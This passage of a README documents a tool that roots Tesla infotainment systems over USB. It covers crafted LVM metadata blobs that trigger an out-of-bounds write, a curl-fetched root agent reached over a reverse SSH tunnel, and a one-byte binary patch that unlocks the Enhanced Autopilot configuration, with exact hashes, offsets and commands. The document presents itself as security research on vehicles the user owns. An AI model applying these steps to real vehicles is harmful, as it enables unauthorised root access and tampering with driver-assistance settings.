**The Atom chip's blob is calculated at runtime** (`retune_blob`): copies a baseline from the AMD original blob, replaces the decimal extents of indices 49/55/59/61 in the VG metadata text with `PE_ATOM` (digit length must match original value, replaced in-place), and recalculates the two CRCs of the `mda_header` (`raw_locn[0].crc` is the text CRC, `mda_header.crc` is the CRC of the 508 bytes excluding the first 4 bytes of the header, both algorithms use LVM2's `crc32(initial value 0xf597a6cf with final value bitwise inverted)`, equivalent to `zlib.crc32(data, 0xf597a6cf ^ 0xffffffff) ^ 0xffffffff`). The Atom blob's sha256 is `5ea143f9b3ea60c5cdd25c66beaa4e2100bbf46bb337037cbd25649452775e2e`. `retune_blob` rejects non-AMD original baselines (preventing secondary tuning on already-tuned blobs) and new values with differing digit lengths.

**Two modifications to the agent script from the original kit** (both traps verified on 200.x versions):
1. **cgroup Migration Block**: LVM pvscan is triggered by udev, and the agent and all its child processes (sshd / revwatch) inherit udev's 200 MiB memory cgroup (dozens of oom_kills and random tunnel drops measured on 200.11). Adding `echo $$ > /sys/fs/cgroup/memory/apps/cgroup.procs` at the start of the agent moves child processes into the 1000 MiB apps cgroup.
2. **Pull `/home/tesla/fixip.sh`**: Uses `curl` (falling back to `wget`) at the end of the agent to pull `http://<PC>:8000/fixip.sh` from `REV_HOSTS` and save it to `/home/tesla/fixip.sh`; `sh fixip.sh` is executed only if the car's native `/var/etc/ssh/ssh_host_ed25519_key` (firmware host key) exists (otherwise its `sshd_tesla.conf` would overwrite the agent's self-built fallback host key configuration). The EAP auto-boot hook in `eap_mod.py` modifies this file (`revwatch.sh` in `fixip.sh` immediately exits if it detects `/tmp/revwatch.pid` is already active, avoiding conflicts).

**revwatch's `@HOSTS@` / `@PORT@` replaced via `sed -i.bak -e`**: The original kit used `sed -i -e`, which works fine with GNU sed, but BSD/macOS `sed -i` treats `-e` as a backup suffix, leaving placeholders intact in the file (`HOSTS="@HOSTS@"` hanging indefinitely). `-i.bak` + `rm -f *.bak` is cross-platform compatible (the car's busybox sed also supports `-i.bak`).

**Full-Disk Write and `--inspect` Judgment**: The entire 128 MiB drive is written sequentially in 4 MiB blocks (some USB bridges perform short writes when writing the whole disk at once), and upon completion, handles are closed, reopened, and read back to verify two blocks: "LBA 0..20 blob + LBA 131072 agent"; `--inspect` reads the same two blocks to determine `is_lvm_boot` (via sha256 comparison) and `has_agent`, and extracts `REV_HOSTS` from the current image. The car's loader runs `printf L | dd of=$D bs=512 seek=131329` on every startup, so **after writing the drive, that 1 byte at LBA 131329 serves as the marker for "whether it has been run by the car"** (`0x4C`, reported by `--inspect`'s `ran` field and `LvmDisk.Inspect`).

**Diagnosis when the Car Doesn't Respond**: `esp32/` contains an ESP32-S3 wireless gadget** (USB mass storage + Wi-Fi AP + HTTP telemetry). It creates a 128 MiB virtual drive in RAM using the same blob, capable of distinguishing between "`pvscan` didn't read at all (enumeration/udev issue)" and "read the MDA but out-of-bounds write missed (pe tuning issue)"; see [esp32/README.md](esp32/README.md). The two blob headers (`usb_blob_amd.h` / `usb_blob_atom.h`) are generated by `lvm_usb.py --emit-esp32-headers`, with `#define G_CHIP_ATOM 1` at the top of the sketch to switch chips; `ran` in telemetry corresponds to the aforementioned `'L'` at LBA 131329.

**USB Drive Capacity**: The image is constructed at 128 MiB (262144×512 B), but in practice triggers successfully on regular 3.75 GB USB drives (device name enumerated by the car may be `/dev/sdb`, and fallback compatibility is already handled in the agent via `D="${D:-/dev/sda}"; [ -b "$D" ] || D=/dev/sda`). Drives smaller than 128 MiB are directly rejected.

**The car blocks inbound port 2222** (testing shows pc-initiated direct connections to the car on 2222 time out), so 300.12 must also use a **reverse tunnel**, `REV_HOSTS` must be correctly populated with the PC's IP; the management console / this program always connects to `127.0.0.1:2200`.

---

### EAP Adaptation for AMD 2026.26.300.12

EAP's `VAPI_autopilot=Enhanced` on AMD 300.12 triggers `CarConfigChangeProcessRestarter`: QtCar restarts, configuration falls back to Basic, and rewriting triggers another restart loop. `eap_mod.py` identifies the native `libQtCarUtils.so.1.0.0` by precise SHA-256, patches the entry point of the exported symbol `CarConfigChangeProcessRestarter::restartProcess()` to `ret`, and bind-mounts it. Subsequently, it stops QtCar/QtCarVehicle, writes the EAP configuration, and then starts the UI to prevent the UI from reading stale configurations. Rollback uninstalls this library patch and restores xpin.

- AMD 300.12 Original Library SHA-256: `0f23fb29509982e93ddf5154e62deef08fbb36fe612ca1d5972e29c869e6d849`
- Patched SHA-256: `677d92e1b98523e7076478f5a71621f867171877a432b98a476e2fa6ad6d1fa1`
- File Offset: `0x47caa0` (Symbol VMA `0x47daa0`), first byte `41` changed to `c3`
- Applies only to the above hash; other builds do not write EAP DataValue unless the `summon` group's "config changes do not auto-reboot" is matched and mounted.
- Zone A Dashcam pre-checks `summon` reboot protection before enablement and refuses simultaneous enablement with `noelon`; QtCar service must maintain the same PID across two state samplings, otherwise Zone A automatically rolls back.
- `drivemodes` enables `FEATURE_autoshiftDREnabled` in addition to GUI/VAPI gating, backing up the original value and verifying via readback first; rollback restores and verifies the original value.## Keys

## Keys

The car's root login private key **`id_tesla`**, reverse tunnel private key **`id_rev`**, and **`host_rev_key`** are not stored in the repository, nor are they **packaged into the dmg / zip** anymore. Upon first run (clicking "Start Service" / generating `fixip.sh`), they are generated on the local machine by `sshkey.py` using `ssh-keygen -t ed25519 -N ""` and placed in the app's private directory:

- macOS: `~/Library/Application Support/TeslaRootSSH/ssh/`
- Windows: `%APPDATA%\TeslaRootSSH\ssh\`

Only the **public key** is rendered into `fixip.sh` / `ssh_agent.sh` (template placeholders `__AUTHORIZED_KEY__` / `__ID_REV_PRIV__`). The `id_tesla` private key always stays local and is used via the 2200 tunnel. `make_fixip.py` (mac) and `win/Fixip.cs` (win) handle the rendering.

**Upgrading from older versions (v1.1.10 and earlier) requires rotating the keys.** The dmgs / zips of v1.1.10 and earlier packaged the same public/private key pair. Anyone who obtained an old release can connect to any car that has ever run an old version of `fixip.sh` (on the same subnet / hotspot / ZeroTier network). Upgrade steps:

1. Update to the new version, and click "Start Service" first to generate new local keys;
2. Delete the old public keys on the car side: `/home/tesla/.ssh/authorized_keys`, `/root/.ssh/authorized_keys` (as well as that line `…IItNlI1mXE…` in tesla.toolbox's `/opt/games/var/WebApp.tesla.toolbox/authorized_keys`);
3. Run the newly generated `fixip.sh` once on the car (re-click "Start SSH Tunnel Only" or plug the USB drive in again); the new public key will be written in;
4. Verify that the new key can log in (`ssh -i ~/Library/Application\ Support/TeslaRootSSH/ssh/id_tesla -p 2200 root@127.0.0.1 id`), and that the old public key can no longer log in.

The old `id_rev` is the same: the new `id_rev` private key of the local machine is written into the new `fixip.sh`, and the old one becomes invalid once replaced.

---

## Implementation Details & Known Pitfalls

**The USB drive write location is `Total Sectors - 2`, not the last sector.** The Windows version `UsbDisk.PayloadOffset()` calculates the offset as `(Device Length / 512 - 2) * 512`, and then aligns it to the real sector boundary; the macOS version `usbdisk.py` does the same. If the wrong location is written, the car cannot read it, and **no error will be thrown**. Note that the LBA displayed in the interface is taken from `IOCTL_DISK_GET_LENGTH_INFO`, not WMI's `Win32_DiskDrive.Size`—the latter can differ from the true value by several megabytes on USB drives with spoofed capacities.

**`catalog.tsv` must be explicitly read as UTF-8.** On Windows, the stdout of Python subprocesses defaults to ANSI (CP936), causing Chinese characters to turn into `????`. Fix: at the beginning of `car_config.py`, when `os.name == "nt"`, call `reconfigure(encoding="utf-8")` on `sys.stdout/stderr`, set `PYTHONUTF8=1` / `PYTHONIOENCODING=utf-8` simultaneously in `Backend.RunPython`, and use `Encoding.UTF8` for reading files.

**Deployment requires copying the entire directory.** Copying only `exe + dll` will cause a `FileNotFoundException` due to the missing `System.Security.Principal.Windows.dll`, resulting in a silent exit. Use `xcopy publish C:\TeslaRootSSH\ /E /I /Y /Q`.

**Reverse SSH port forwarding must be explicitly allowed.** asyncssh's `SSHServer.server_requested()` determines whether to accept `ssh -R`; if not implemented, the car's `ssh -R` fails silently and `revwatch` retries infinitely. The allowance condition in this project is `listen_host ∈ {127.0.0.1, localhost, ::1}` and `listen_port ∈ {2200, 2201}`.

**4K logical sector drives are handled (dual-platform).** The Windows version `UsbDisk.Write()` first queries `IOCTL_DISK_GET_DRIVE_GEOMETRY_EX` to get the true logical sector size; the macOS version `usbdisk.disk_info()` fetches `DeviceBlockSize` from `diskutil info -plist`. Both "read the whole block → modify the last 512 bytes → write the whole block", making 4Kn drives writable as well. Windows writes use `FILE_FLAG_WRITE_THROUGH`, and both platforms **close the handle, reopen it, and read back** during verification to bypass write caching. Failure messages include Win32 error code descriptions in Chinese (write protection / 4Kn parameter error / device busy / spoofed capacity) or the first mismatched byte position, instead of uniformly reporting "read-back verification failed".

**macOS privilege escalation for disk writing goes through AppleScript; quotes must be double quotes.** The script string for `do shell script <script> with administrator privileges` in `main.swift` must use `Backend.osaq()` (AppleScript double-quote literal, escaping `\` and `"`), and cannot use `Backend.q()` (shell single quotes). The latter is not a string delimiter in AppleScript and will throw `syntax error: ... but found unknown token (-2741)`, displaying as "❌ Creation Failed" on the interface.

**Specifying the IP explicitly is recommended when using multiple network adapters.** Auto-detection will write the private IPs of VPNs, Parallels, and various virtual network adapters into the trigger command, and the car will `curl` them one by one (with a 3-second timeout each). Use `--ips` (mac) or select the network adapter directly on page ① (Windows) to write only "the IP of the PC on the same subnet as the car", which is both fast and stable.

**Runtime files are strictly forbidden from being written into the App bundle (since v1.1.13).** Logs `*.out` / `*.log`, `job.txt`, `remote/`, `fixip.sh`, `usb_diag_*.log` were previously written into `Contents/Resources/scripts/`. As soon as the App started the service, new files appeared inside the bundle, breaking the code signature seal (`codesign --verify --deep --strict` reported `a sealed resource is missing or invalid`). Once the seal is broken, macOS TCC no longer recognizes the "Full Disk Access" checkbox, so even after osascript escalates privileges to euid=0, writing to `/dev/rdiskN` still results in `Operation not permitted(1)` (reporting "Both disk-writing paths denied … Still denied as root, indicating TCC has not covered this process"). Now they are uniformly written to the app's private directory `~/Library/Application Support/TeslaRootSSH/run/` (win: `%APPDATA%\TeslaRootSSH\run\`, see `sshkey.run_dir()` / `Backend.RunDir`), leaving only read-only resources in the bundle. Verification: `codesign --verify --deep --strict /Applications/RootSSH.app` should output `valid on disk`, and remain valid after starting the service.

---

## FAQ

**Q: Status keeps showing "Car Tunnel 2200: Disconnected"?**
Check whether the computer and the car are on the same mutually accessible Wi-Fi; check `cat /home/tesla/revwatch.log` on the car side to see which IPs it tried; confirm that the firewall allows ports 8000 / 2222.

**Q: Connection lost after changing Wi-Fi?**
You need to recreate the USB drive — the PC IP at that time was hardcoded into the trigger command. Once landed once, you can also use "Start SSH Tunnel Only" + manual `sh /home/tesla/fixip.sh` on the car side (the new IP will be refilled into `fixip.sh` by `netinfo`).

**Q: Will the files on the USB drive be wiped?**
The 200.x `REMOVE_CMD` chain will not — it only writes to the single 512-byte sector at the very end (N-2), and "Restore USB Drive Original Sector" can revert it (backed up to `.bak` first).
**The 300.12 LVM chain will** — it writes a 128 MiB image to the entire disk (the file system cannot be read, requiring a reformat to be used as a regular USB drive); therefore, it is a separate button with a confirmation prompt before writing. Please use a dedicated drive.

**Q: Which button should a 300.12 car click? What about 200.11?**
Check the car's "Software → Version": **2026.26.300.12 → Page ①, Area 2b "Create 300.12 LVM Trigger Drive (Full Disk Write)"** (this will wipe the USB drive; select AMD or Atom for chip, reverse SSH proxy by default, or sector mailbox if you want to bypass network verification); **2026.26.200.11 and earlier → Area 2 + Area 3 "One-click Create USB Drive and Start SSH"** (writes only the last sector, does not wipe the disk).
The same USB drive cannot be used for both purposes: writing a 128 MiB image to the entire disk will overwrite the `REMOVE_CMD` payload at the last sector, while conversely, a 200.11 drive lacks an LBA0 that can be recognized as `LVM2_member` by `blkid`. If you are unsure of the firmware, first select the "Sector Mailbox" drive in Area 2b of 300.12 (without disturbing PC services, plug into the car for 10 seconds and plug back in to check whether `--inspect` / "LVM Drive Check" output area contains `uid=0(root)`) to confirm.

**Q: On macOS, writing to the disk for 300.12 reports "Cannot read device geometry (/dev/disk4) (Process euid=0)"?**
This is not a permission issue (euid=0 indicates successful privilege escalation), but rather that capacity wasn't read during the geometry step — the old `DiskWriter.geometry()` only relied on a single path: `open(/dev/diskN)+DKIOC ioctl`. If the drive was busy/disk number changed/open was rejected, the entire statement failed. Since v1.1.10, it tries three paths sequentially and surfaces the errno: ① `open` dual nodes (`/dev/rdiskN` and `/dev/diskN`) + `DKIOCGETBLOCKSIZE/BLOCKCOUNT`; ② **IOKit reads IOMedia's `Size`/`BlockSize` directly (without opening the device node; capacity can be obtained even if TCC rejects the open)**; ③ `diskutil info -plist` (`TotalSize`/`DeviceBlockSize`). It only errors out if all three paths fail, and provides troubleshooting text: "whether the node exists / is it a whole disk / is it a partition or synthesized APFS container / whether to refresh the USB drive".
Additionally, the GUI re-verifies whether the `selectedDisk` node still exists before privilege escalation (`/dev/disk4` may have turned into another device after unplugging or re-enumeration); if not, it automatically refreshes the list and prompts for re-selection. Diagnostic command: `Contents/MacOS/RootSSH --write-probe /dev/diskN` (outputs euid / CDHash / two open paths errno / `geom_source`=`ioctl|iokit|diskutil` / `geom_err` / `geom_total` / `geom_bps`).

**Q: The configuration read on page ② is empty?**
When the tunnel is disconnected, it falls back to the built-in `catalog.tsv` (320 items, containing only default values without current values). Once connected, it uses `car_config.py --dump` to read the real values from the car.

**Q: Will the AI page send my car data out?**
No. The API address / Key / model are saved locally only and are not packaged into the program. What gets sent to the model are candidate key names and descriptions, while writing is always executed by the local `sdv` with read-back verification.

---

## Disclaimer

This project is intended solely for security research and self-debugging of vehicles **owned by you or authorized to you**.

- Physical prerequisite: Access to the car's USB port
- Applicable prerequisite: 200.x and earlier firmware support the udev `REMOVE_CMD` trigger chain (and `libblkid` exports `E:xxx` as environment variables); 2026.26.300.12 uses the LVM PV metadata trigger chain (`lvm_usb.py` / Area 2b button); both chains require empirical testing
- Modifying car configurations carries risks, which may lead to functional anomalies or OTA failures. **Please note down the original values, confirm after modification, and then leave**; the program will automatically back up before writing
- Please clean up after research concludes: `/home/tesla/fixip.sh`, `revwatch.sh`, `.ssh/sshd_tesla.conf`, and boot startup on the car; click "Stop Background Service" or run `./run.sh stop` on the computer

All consequences arising from the use of this project are borne entirely by the user.